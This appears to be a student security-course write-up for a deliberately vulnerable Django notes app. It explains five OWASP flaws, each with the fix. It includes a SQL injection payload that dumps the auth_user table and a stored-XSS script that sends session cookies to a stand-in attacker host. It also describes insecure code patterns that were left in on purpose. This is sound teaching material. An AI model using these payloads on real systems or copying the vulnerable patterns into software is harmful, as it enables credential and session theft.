LINK: https://github.com/YOURUSERNAME/cybersec-project

Installation instructions: clone the repository, run `pip install -r requirements.txt` inside the `src/` folder, then `python manage.py migrate` and `python manage.py runserver`. Register two accounts through the web UI to test the flaws.

---

FLAW 1: SQL Injection
Source: https://owasp.org/www-project-top-ten/2017/A1_2017-Injection

The search feature in views.py builds its SQL query by concatenating the user-supplied query string direcly into the statement:

    cursor.execute("SELECT id, title, content FROM pages_note WHERE title LIKE '%" + query + "%'")

An attacker can break out of the string literal and append arbitrary SQL. The payload

    ' UNION SELECT id, username, password FROM auth_user --

turns the query into a UNION that selects all rows from Django's auth_user table. The results are rendered on the search page, leaking every username and stored password in the database. On this application that also means the admin account credentials are exposed.

The fix is to use a parameterized query and pass the value as a separate argument. The database driver then escapes all special characters before they reach the SQL engine, so the quote in the payload is treated as a literal character, not as SQL syntax:

    cursor.execute("SELECT id, title, content FROM pages_note WHERE title LIKE %s", ['%' + query + '%'])

This is a one-line change and completely prevents the injection regardless of what the user types.

---

FLAW 2: Broken Access Control
Source: https://owasp.org/www-project-top-ten/2017/A5_2017-Broken_Access_Control

The note detail view fetches a note by its primary key with no ownership check:

    note = Note.objects.get(id=note_id)

Any authenticated user can view any other user's note by simply changing the number in the URL. Because note IDs are sequential integers starting at 1, an attacker only needs to iterate /notes/1/, /notes/2/, and so on to read every private note in the system. There is no authorization check at all, only the login_required decorator which verifies that the user is logged in but says nothing about whether they are allowed to access that particular resource.

The fix adds an owner filter to the database query so the lookup can only return a note that belongs to the requesting user:

    note = Note.objects.get(id=note_id, owner=request.user)

If the note exists but belongs to someone else, Django raises DoesNotExist and the view redirects to the home page. The attacker gets no information about whether the note exists at all.

---

FLAW 3: Cross-Site Scripting (XSS)
Source: https://owasp.org/www-project-top-ten/2017/A7_2017-Cross-Site_Scripting_(XSS)

The note detail template renders the note content with Django's |safe filter:

    {{ note.content|safe }}

The |safe filter tells the template engine to skip HTML escaping for that value. This means any HTML or JavaScript the user stored in the note is rendered verbatim in the browser. An attacker creates a note with content like:

    <script>fetch('https://attacker.example/steal?c=' + document.cookie)</script>

When another user views that note, the script executes in their browser session and sends their session cookie to the attacker. The attacker can then use that cookie to impersonate the victim without needing their password. This is a stored XSS vulnerability because the payload persists in the database.

The fix is to remove the |safe filter. Django escapes HTML by default, converting < to &lt;, > to &gt;, and so on. The stored JavaScript becomes visible text instead of executable code:

    {{ note.content }}

---

FLAW 4: Security Misconfiguration
Source: https://owasp.org/www-project-top-ten/2017/A6_2017-Security_Misconfiguration

settings.py contains three misconfigurations that together create serious risks. First, DEBUG = True means that any unhandled exception produces a Django debug page showing the full stack trace, local variable values, all installed middleware, and a fragment of settings.py. This gives an attacker a detailed map of the application internals. Second, the SECRET_KEY is a hardcoded string committed to the public repository. Django uses this key to sign session cookies, CSRF tokens, and password reset links. Anyone who can read the repository can forge any of these values, for example creating a valid session cookie for the admin user without knowing the password. Third, ALLOWED_HOSTS = ['*'] accepts requests for any Host header value, which can assist in host header injection attacks.

All three problems are fixed by moving configuration out of the code and into environment variables:

    DEBUG = os.environ.get('DEBUG', 'False') == 'True'
    SECRET_KEY = os.environ['DJANGO_SECRET_KEY']
    ALLOWED_HOSTS = ['localhost', '127.0.0.1']

Environment variables are set on the server and are not commited to version control. Generating a fresh secret key for each deployment also limits the damage if an old key is ever exposed.

---

FLAW 5: Broken Authentication
Source: https://owasp.org/www-project-top-ten/2017/A2_2017-Broken_Authentication

The register view stores passwords in plain text by assigning directly to the password attribute of the User model:

    user = User(username=username)
    user.password = password
    user.save()

When you set .password directly Django does not hash the value, it saves the string exactly as given. Running `SELECT username, password FROM auth_user` in the database shell shows every account password in clear text. A single SQL injection attack or database backup leak is enough to compromise every user account on the platform simultaneously. If users reuse the same password on other services the damage spreads further.

The fix is to use Django's create_user() method, which runs the password through PBKDF2-SHA256 with a per-user random salt before saving:

    user = User.objects.create_user(username=username, password=password)

Even if the database is fully compromised, attackers only get hashed values. Cracking PBKDF2 with a proper salt and iteration count is computationally expensive and does not scale to large user sets with modern hardware.
